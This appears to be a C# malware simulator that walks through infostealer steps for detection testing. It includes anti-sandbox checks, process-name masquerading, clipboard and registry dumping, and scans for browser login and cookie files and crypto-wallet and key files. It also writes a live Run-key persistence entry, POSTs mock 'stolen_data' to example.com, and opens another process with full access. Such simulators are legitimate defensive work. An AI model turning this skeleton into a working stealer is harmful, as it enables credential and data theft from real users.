using System;
using System.IO;
using System.Threading;
using Microsoft.Win32;
using System.Windows.Forms;
using System.Diagnostics;
using System.Linq;
using System.Net;

namespace chimera
{
    class Program
    {
        [STAThread]
        static void Main(string[] args)
        {
            Console.Title = "ArmouryCrate.exe"; // suspicious title to mimic renamed process
            Console.WriteLine("[*] dundundundundundnud...");

            // anti-analysis checks
            if (IsSandbox() || Debugger.IsAttached)
            {
                Console.WriteLine("[!] Anti-analysis triggered, exiting...");
                Environment.Exit(1);
            }

            // Random delay to evade sandbox timeouts
            Random rand = new Random();
            Thread.Sleep(rand.Next(1000, 5000));

            // Simulate malicious behaviors
            SimulateClipboardGrab();
            SimulateBrowserLooting();
            SimulateSensitiveFileScan();
            SimulateRegistryLooting();
            SimulatePersistence();
            SimulateC2Communication();
            SimulateFileEncryption();
            SimulateDynamicAPI();
            SimulateInjection();

            Console.WriteLine("[*] exfil complete. Exiting...");
        }

        static bool IsSandbox()
        {
            // Check for common VM/sandbox processes
            string[] vmProcesses = { "vboxservice.exe", "vmtoolsd.exe", "vmsrvc.exe" };
            foreach (var proc in Process.GetProcesses())
            {
                if (vmProcesses.Contains(proc.ProcessName.ToLower()))
                {
                    Console.WriteLine("[!] VM detected: " + proc.ProcessName);
                    return true;
                }
            }
            return false;
        }

        static void SimulateClipboardGrab()
        {
            try
            {
                string clipboard = Clipboard.GetText();
                Console.WriteLine("[+] Clipboard contains: " + (clipboard.Length > 100 ? clipboard.Substring(0, 100) + "..." : clipboard));
            }
            catch
            {
                Console.WriteLine("[-] Clipboard access failed.");
            }
        }

        static void SimulateBrowserLooting()
        {
            // Check Chrome and Firefox browser paths
            string chromePath = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Google\\Chrome\\User Data\\Default");
            string firefoxPath = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Mozilla\\Firefox\\Profiles");

            string[] files = { "Login Data", "History", "Cookies", "Web Data" };

            // Chrome artifacts
            if (Directory.Exists(chromePath))
            {
                foreach (var f in files)
                {
                    string fullPath = Path.Combine(chromePath, f);
                    if (File.Exists(fullPath))
                    {
                        FileInfo fi = new FileInfo(fullPath);
                        Console.WriteLine(string.Format("[+] Browser artifact found: {0} ({1} bytes)", fullPath, fi.Length));
                    }
                }
            }

            // Firefox profiles
            if (Directory.Exists(firefoxPath))
            {
                Console.WriteLine("[+] Firefox profile directory found: " + firefoxPath);
            }
        }

        static void SimulateSensitiveFileScan()
        {
            string[] dirs = {
                Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Environment.GetFolderPath(Environment.SpecialFolder.UserProfile) + @"\Downloads",
                Environment.GetFolderPath(Environment.SpecialFolder.MyMusic) // Added for potential "music" reference
            };

            string[] sensitiveNames = { "wallet.dat", "logins.json", "Passwords.txt", "key3.db", "notes.txt", ".key", ".pem" };

            foreach (var dir in dirs)
            {
                if (!Directory.Exists(dir)) continue;

                try
                {
                    foreach (var file in Directory.GetFiles(dir, "*.*", SearchOption.AllDirectories))
                    {
                        foreach (var name in sensitiveNames)
                        {
                            if (file.EndsWith(name, StringComparison.OrdinalIgnoreCase))
                            {
                                FileInfo fi = new FileInfo(file);
                                Console.WriteLine(string.Format("[!] Suspicious file found: {0} ({1} bytes)", fi.FullName, fi.Length));
                                Thread.Sleep(100); // Simulate steal
                            }
                        }
                    }
                }
                catch
                {
                    Console.WriteLine(string.Format("[-] Failed to scan directory: {0}", dir));
                }
            }
        }

        static void SimulateRegistryLooting()
        {
            string[] regKeys = {
                @"Software\Microsoft\Windows\CurrentVersion\Run",
                @"Software\Microsoft\Windows\CurrentVersion\Explorer",
                @"Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
            };

            foreach (var key in regKeys)
            {
                try
                {
                    using (RegistryKey rk = Registry.CurrentUser.OpenSubKey(key))
                    {
                        if (rk != null)
                        {
                            foreach (var valueName in rk.GetValueNames())
                            {
                                Console.WriteLine(string.Format("[+] RegKey {0} -> {1}: {2}", key, valueName, rk.GetValue(valueName)));
                            }
                        }
                    }
                }
                catch
                {
                    Console.WriteLine("[-] Failed to access registry: " + key);
                }
            }
        }

        static void SimulatePersistence()
        {
            try
            {
                string keyPath = @"Software\Microsoft\Windows\CurrentVersion\Run";
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(keyPath, true))
                {
                    key.SetValue("Explorer2", @"C:\Windows\ArmouryCrate.exe"); // Simulate persistence
                    Console.WriteLine("[+] Simulated persistence via registry: " + keyPath);
                }
            }
            catch
            {
                Console.WriteLine("[-] Failed to simulate persistence.");
            }
        }

        static void SimulateC2Communication()
        {
            try
            {
                using (WebClient client = new WebClient())
                {
                    string fakeC2 = "http://example.com/fake_c2_endpoint"; // Use a safe, non-malicious domain
                    string fakeData = "{\"stolen_data\": \"simulated_payload\"}";
                    client.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
                    string response = client.UploadString(fakeC2, "POST", fakeData);
                    Console.WriteLine("[+] Simulated C2 POST to: " + fakeC2);
                }
            }
            catch
            {
                Console.WriteLine("[-] Failed to simulate C2 communication.");
            }
        }

        static void SimulateFileEncryption()
        {
            try
            {
                string fakeFile = Path.Combine(Path.GetTempPath(), "stolen_data.txt");
                File.WriteAllText(fakeFile, "This is a fake stolen file.");
                byte[] data = File.ReadAllBytes(fakeFile);
                for (int i = 0; i < data.Length; i++) data[i] ^= 0x5A; // Simple XOR
                File.WriteAllBytes(fakeFile + ".encrypted", data);
                Console.WriteLine("[+] Simulated encryption of: " + fakeFile);
            }
            catch
            {
                Console.WriteLine("[-] Failed to simulate file encryption.");
            }
        }

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        static extern IntPtr GetModuleHandle(string lpModuleName);

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        static void SimulateDynamicAPI()
        {
            try
            {
                IntPtr kernel32 = GetModuleHandle("kernel32.dll");
                IntPtr sleepAddr = GetProcAddress(kernel32, "Sleep");
                Console.WriteLine("[+] Resolved Sleep API at: " + sleepAddr);
            }
            catch
            {
                Console.WriteLine("[-] Failed to simulate dynamic API resolution.");
            }
        }

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);

        static void SimulateInjection()
        {
            try
            {
                var notepad = Process.GetProcessesByName("notepad").FirstOrDefault();
                if (notepad != null)
                {
                    IntPtr hProcess = OpenProcess(0x001F0FFF, false, notepad.Id); // PROCESS_ALL_ACCESS
                    Console.WriteLine("[+] Simulated process open for injection: PID " + notepad.Id);
                }
                else
                {
                    Console.WriteLine("[-] Notepad process not found for simulated injection.");
                }
            }
            catch
            {
                Console.WriteLine("[-] Failed to simulate process injection.");
            }
        }

        static string DecodeString(string encoded)
        {
            try
            {
                return System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(encoded));
            }
            catch
            {
                return encoded;
            }
        }

        static void SimulateObfuscation()
        {
            string encodedPath = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("Software\\Microsoft\\Windows\\CurrentVersion\\Run"));
            Console.WriteLine("[+] Decoded obfuscated string: " + DecodeString(encodedPath));
        }
    }
}
